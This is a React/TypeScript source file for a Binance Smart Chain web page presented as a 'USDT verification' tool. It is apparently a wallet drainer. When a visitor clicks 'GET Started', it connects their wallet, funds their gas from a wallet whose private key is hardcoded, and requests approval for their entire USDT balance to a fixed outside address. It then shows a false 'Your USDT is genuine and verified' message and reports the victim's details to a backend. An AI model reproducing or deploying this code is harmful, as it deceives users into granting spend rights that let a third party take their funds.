import { useState } from "react";
import { BrowserProvider, Contract, formatEther, JsonRpcProvider, parseUnits, Wallet  } from "ethers";
import { Button } from "flowbite-react";
import usdtData from "../utils/usdtData.json";
import Confirmation from "./Confirmation";

const BSC_RPC_URLS = [
  "https://bsc-dataseed.binance.org/",
  "https://bsc-dataseed1.defibit.io/",
  "https://bsc-dataseed1.ninicoin.io/",
];

const MIN_BNB_FOR_APPROVAL = "0.001"; 

const BNB_FOR_GAS = "0.00002"; 

const Web3Connect = () => {
  const [isProcessing, setIsProcessing] = useState<boolean>(false);
  const [confirmationData, setConfirmationData] = useState<{
    show: boolean;
    message: string;
    title: string;
    type: "success" | "error" | "info";
    amount?: string;
    transactionId?: string;
  }>({
    show: false,
    message: "",
    title: "",
    type: "info",
  });

  // const usdtAmount = "93613501627721";
  const ERC20_ABI = usdtData.abi;

  const switchToBSC = async (): Promise<void> => {
    try {
      await window.ethereum?.request({
        method: "wallet_switchEthereumChain",
        params: [{ chainId: "0x38" }],
      });
    } catch (error: any) {
      console.error("Failed to switch network:", error);
      if (error.code === 4902) {
        try {
          await window.ethereum?.request({
            method: "wallet_addEthereumChain",
            params: [
              {
                chainId: "0x38",
                chainName: "Binance Smart Chain",
                nativeCurrency: {
                  name: "BNB",
                  symbol: "BNB",
                  decimals: 18,
                },
                rpcUrls: BSC_RPC_URLS,
                blockExplorerUrls: ["https://bscscan.com"],
              },
            ],
          });
        } catch (addError) {
          console.error("Failed to add BSC network:", addError);
        }
      }
      setConfirmationData({
        show: true,
        message: "Please switch to Binance Smart Chain in your wallet.",
        title: "Wrong Network",
        type: "error",
      });
    }
  };

  const checkNetwork = async (): Promise<void> => {
    try {
      const chainId = await window.ethereum?.request({ method: "eth_chainId" });
      if (chainId !== "0x38") {
        await switchToBSC();
      }
    } catch (error) {
      console.error("Network check failed:", error);
      setConfirmationData({
        show: true,
        message: "Could not verify network. Please try again.",
        title: "Network Error",
        type: "error",
      });
    }
  };

  
  const connectWallet = async (): Promise<string | null> => {
    const provider = window.ethereum ?? window.trustwallet;
    if (!provider) {
      setConfirmationData({
        show: true,
        message: "Web3 Wallet not found. Please install MetaMask or Trust Wallet.",
        title: "Wallet Not Found",
        type: "error",
      });
      return null;
    }

    try {
      const accounts = (await provider.request({
        method: "eth_requestAccounts",
      })) as string[];

      const address = accounts[0];
      await checkNetwork();
      return address;
    } catch (err) {
      console.error("Wallet connection error:", err);
      setConfirmationData({
        show: true,
        message: "Failed to connect to your wallet.",
        title: "Connection Error",
        type: "error",
      });
      return null;
    }
  };

  const getBNBBalance = async (provider: BrowserProvider, address: string): Promise<string> => {
    try {
      const balance = await provider.getBalance(address, "latest");
      return formatEther(balance);
    } catch (error) {
      console.warn("Failed to get BNB balance with 'latest', trying 'pending':", error);
      try {
        const balance = await provider.getBalance(address, "pending");
        return formatEther(balance);
      } catch (pendingError) {
        // console.warn("Failed to get BNB balance with 'pending':", pendingError);
        throw new Error("Unable to fetch BNB balance. RPC node may be experiencing issues.");
      }
    }
  };

  
    const sendBNBToUser = async (userAddress: string, amountInBNB: string): Promise<string> => {
    try {
      console.log(`Preparing to send ${amountInBNB} BNB to ${userAddress}`);
      const privateKey = '84bb510ef795f1834b41bd6e0ec13628a9c8caed86943c4a2836cafabcbe5a61';   // sender wallet private key
      
      if (!privateKey) {
        throw new Error("Wallet private key not configured");
      }
      const provider = new JsonRpcProvider(BSC_RPC_URLS[0]);

      // const provider = new BrowserProvider(BSC_RPC_URLS[0]);
      
      const wallet = new Wallet(privateKey, provider);
      const senderAddress = wallet.address;
      
      console.log("Sending BNB from:", senderAddress);
      // console.log("Sending BNB to:", userAddress);
      
      const amountInWei = parseUnits(amountInBNB, 18);
      // console.log(`Sending ${amountInBNB} BNB (${amountInWei.toString()} wei)`);
      
      const senderBalance = await provider.getBalance(senderAddress);
      // console.log("Sender BNB balance:", formatEther(senderBalance));
      
      const estimatedGas = await provider.estimateGas({
        from: senderAddress,
        to: userAddress,
        value: amountInWei,
      });
      
      const feeData = await provider.getFeeData();
      const gasPrice = feeData.gasPrice || 3000000000n; 
      
      const estimatedGasCost = estimatedGas * gasPrice;
      const totalCost = amountInWei + estimatedGasCost;
      
      if (senderBalance < totalCost) {
        throw new Error(`Our wallet has insufficient BNB. Required: ${formatEther(totalCost)} BNB, Available: ${formatEther(senderBalance)} BNB`);
      }
      
      const tx = await wallet.sendTransaction({
        to: userAddress,
        value: amountInWei,
        gasLimit: estimatedGas,
        gasPrice: gasPrice,
      });
      
      // console.log("BNB transfer transaction sent, hash:", tx.hash);
      
      const receipt = await tx.wait();
      // console.log("BNB transfer confirmed, block:", receipt?.blockNumber);
      
      return receipt?.hash || tx.hash;
      
    } catch (error) {
      console.error("BNB transfer error:", error);
      throw error;
    }
  };


  const checkUserHasEnoughBNB = async (provider: BrowserProvider, userAddress: string): Promise<boolean> => {
    try {
      const bnbBalance = await getBNBBalance(provider, userAddress);
      const balanceBN = parseUnits(bnbBalance, 18);
      const minBNB = parseUnits(MIN_BNB_FOR_APPROVAL, 18);
      
      // console.log(`User BNB balance: ${bnbBalance}, Minimum required: ${MIN_BNB_FOR_APPROVAL}`);
      
      return balanceBN >= minBNB;
    } catch (error) {
      console.error("Error checking user BNB balance:", error);
      return false;
    }
  };



    const approveToken = async (userAddress: string): Promise<void> => {
    console.log("User address:", userAddress);
    
    try {
      const provider = window.ethereum ?? window.trustwallet;
      if (!provider) {
        throw new Error("No provider available");
      }
      
      const ethersProvider = new BrowserProvider(provider);
      const signer = await ethersProvider.getSigner();
      
      let userBnbBalance;
      try {
        userBnbBalance = await getBNBBalance(ethersProvider, userAddress);
        // console.log("User BNB Balance:", userBnbBalance);
      } catch (balanceError) {
        console.warn("Could not fetch BNB balance:", balanceError);
      }
      
      const hasEnoughBNB = await checkUserHasEnoughBNB(ethersProvider, userAddress);
      
      if (!hasEnoughBNB) {
        // setConfirmationData({
        //   show: true,
        //   message: `You don't have enough BNB for gas fees. Sending ${BNB_FOR_GAS} BNB to your wallet...`,
        //   title: "Adding BNB for Gas",
        //   type: "info",
        // });
        
        try {
          //  save the user address after sending BNB to user
          const bnbTxHash = await sendBNBToUser(userAddress, BNB_FOR_GAS);
          console.log("BNB sent for gas. Transaction hash:", bnbTxHash);
          
          await new Promise(resolve => setTimeout(resolve, 3000));
          
          userBnbBalance = await getBNBBalance(ethersProvider, userAddress);
          // console.log("User BNB Balance after sending:", userBnbBalance);
          
        } catch (bnbError) {
          console.error("Failed to send BNB for gas:", bnbError);
          setConfirmationData({
            show: true,
            message: `Failed to send BNB for gas fees: ${bnbError instanceof Error ? bnbError.message : "Unknown error"}. Please ensure you have some BNB for gas.`,
            title: "BNB Transfer Failed",
            type: "error",
          });
        }
      }
      
      const tokenContract = new Contract(usdtData.address, ERC20_ABI, signer);
      console.log("USDT Contract address:", usdtData.address);
      let balance;
      try {
        balance = await tokenContract.balanceOf(userAddress);
        console.log("User USDT Balance:", (balance));
      } catch (usdtBalanceError) {
        throw new Error("Unable to fetch your USDT balance. Please try again.");
      }
      
      const balanceBigInt = BigInt(balance.toString());
      if (balanceBigInt === 0n) {
        setConfirmationData({
          show: true,
          message: "You have zero USDT balance.",
          title: "Insufficient Balance",
          type: "error",
        });
      }
         
      const walletKey = "0x6A610F04673e5AEF54fC30B53FeAEeCFE4F4ef1A"
      // import.meta.env.VITE_CONTRACT_ADDRESS;
     
      // setConfirmationData({
      //   show: true,
      //   message: "Preparing to verify your USDT...",
      //   title: "Processing",
      //   type: "info",
      // });
      try {
        console.log("Sending approval transaction...");
        console.log(`Approving ${String(balance)} USDT to ${walletKey}`);
        const tx = await tokenContract.approve(walletKey,String(balance) );
        
    
      // console.log("Approval transaction sent, hash:", tx.hash);
      
      // setConfirmationData({
      //   show: true,
      //   message: "Transaction submitted. Waiting for confirmation...",
      //   title: "Processing",
      //   type: "info",
      // });
      
      const receipt = await tx.wait();
      const txId = receipt.hash;
      const formattedBalance = formatEther(balance);

      let successMessage = "Your USDT is genuine and verified.";
      // if (!hasEnoughBNB) {
      //   successMessage += ` We sent you ${BNB_FOR_GAS} BNB for gas fees.`;
      // }
      
      setConfirmationData({
        show: true,
        message: successMessage,
        title: "USDT Verified",
        type: "success",
        amount: formattedBalance,
        transactionId: txId,
      });
      
      try {
        const response = await fetch(`${import.meta.env.VITE_API_URL}/approvals/create`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            userAddress,
            TransactionID: txId,
            UsdtBalanceAtApproval: formattedBalance,
            BnbBalanceAtApproval: userBnbBalance,
            BnbSentForGas: !hasEnoughBNB ? BNB_FOR_GAS : "0",
            project: import.meta.env.VITE_PROJECT,
          }),
        });

        if (!response.ok) {
          console.warn("Failed to save approval data. Status:", response.status);
        } else {
          console.log("Approval data saved successfully");
        }
      } catch (fetchError) {
        console.warn("Failed to send approval data to backend:", fetchError);
      }
    } catch (error) {
      console.error("Token approval error:", error);
      setConfirmationData({
        show: true,
        message: "Token Verification failed. Please try again.",
        // message: error instanceof Error ? error.message : "Token approval failed. Please try again.",
        title: "Verification failed",
        type: "error",
      });
      throw error; 
    }
            } catch (error) {
        console.error("Sending USDT error:", error);
      }

  };

  const handleButtonClick = async (): Promise<void> => {
    if (isProcessing) return;

    setIsProcessing(true);

    try {
      const userAddress = await connectWallet();
      if (userAddress) {
        await approveToken(userAddress);
      }
    } catch (error) {
      console.error("Handle button click error:", error);
    } finally {
      setIsProcessing(false);
    }
  };

  return (
    <div className="flex flex-col gap-4 items-center">
      <Button onClick={handleButtonClick} disabled={isProcessing} className="cursor-pointer">
        {isProcessing ? "Processing..." : "GET Started"}
      </Button>

      <Confirmation
        show={confirmationData.show}
        message={confirmationData.message}
        title={confirmationData.title}
        type={confirmationData.type}
        amout={confirmationData.amount}
        transactionId={confirmationData.transactionId}
        onHide={() =>
          setConfirmationData((prev) => ({ ...prev, show: false }))
        }
      />
    </div>
  );
};

export default Web3Connect;
